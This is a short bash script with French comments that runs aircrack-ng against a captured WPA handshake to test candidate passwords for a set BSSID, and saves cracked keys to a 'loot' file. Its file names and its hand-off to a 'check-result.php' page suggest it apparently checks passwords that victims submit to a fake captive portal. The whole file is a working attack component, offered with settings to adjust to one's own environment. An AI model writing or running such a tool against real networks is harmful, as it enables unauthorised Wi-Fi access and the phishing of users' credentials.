#!/bin/bash

# Configuration - modifiable selon ton environnement
BSSID="00:1E:2A:BE:EF:00" # Remplace par le BSSID de ton réseau capturé
CAP_LOC="/root/demo.cap" # Chemin vers demo.cap (modifie selon ton emplacement)
TEMP_ATTEMPT="/tmp/airport_attempt_tmp.txt" # Input wordlist
LOOT_FILE="/tmp/airport_loot.txt" # Fichier temporaire pour éviter les conflits
TEMP_CREDS="/tmp/airport_creds_tmp.txt" # tmp loot file to avoid loot being overwritten

# Vérifications de sécurité
if [ ! -f "${CAP_LOC}" ]; then
    echo "ERREUR: Fichier .cap non trouvé: ${CAP_LOC}" > "${TEMP_CREDS}"
    exit 1
fi

if [ ! -f "${TEMP_ATTEMPT}" ]; then
    echo "ERREUR: Fichier de mot de passe non trouvé: ${TEMP_ATTEMPT}" > "${TEMP_CREDS}"
    exit 1
fi

# Vérifier qu'aircrack-ng est installé
if ! command -v aircrack-ng &> /dev/null; then
    echo "ERREUR: aircrack-ng n'est pas installé" > "${TEMP_CREDS}"
    exit 1
fi

# Log de debug (optionnel)
echo "[$(date)] Testing password against ${CAP_LOC} with BSSID ${BSSID}" >> /tmp/airport_debug.log

# Run aircrack-ng et capturer la sortie complète
OUTPUT=$(aircrack-ng -a 2 -b "${BSSID}" -w "${TEMP_ATTEMPT}" "${CAP_LOC}" 2>&1)

# Vérifier si le mot de passe est correct
if echo "${OUTPUT}" | grep -q "KEY FOUND!"; then
    # Extraire le mot de passe trouvé et nettoyer les codes ANSI
    PASSWORD=$(echo "${OUTPUT}" | grep "KEY FOUND!" | sed -n 's/.*\[\(.*\)\].*/\1/p' | sed -E "s/\x1B\[([0-9]{1,2}(;[0-9]{1,2})*)?[mGKFH]//g")
    echo "SUCCESS: ${PASSWORD}" > "${TEMP_CREDS}"
    echo "PASSWORD CRACKED: ${PASSWORD}" >> "${LOOT_FILE}"
    echo "[$(date)] Password found: ${PASSWORD}" >> /tmp/airport_debug.log
    exit 0
else
    # Écrire explicitement l'échec dans le fichier pour que check-result.php le détecte
    echo "FAILED: Password incorrect" > "${TEMP_CREDS}"
    echo "[$(date)] Password incorrect" >> /tmp/airport_debug.log
    exit 1
fi 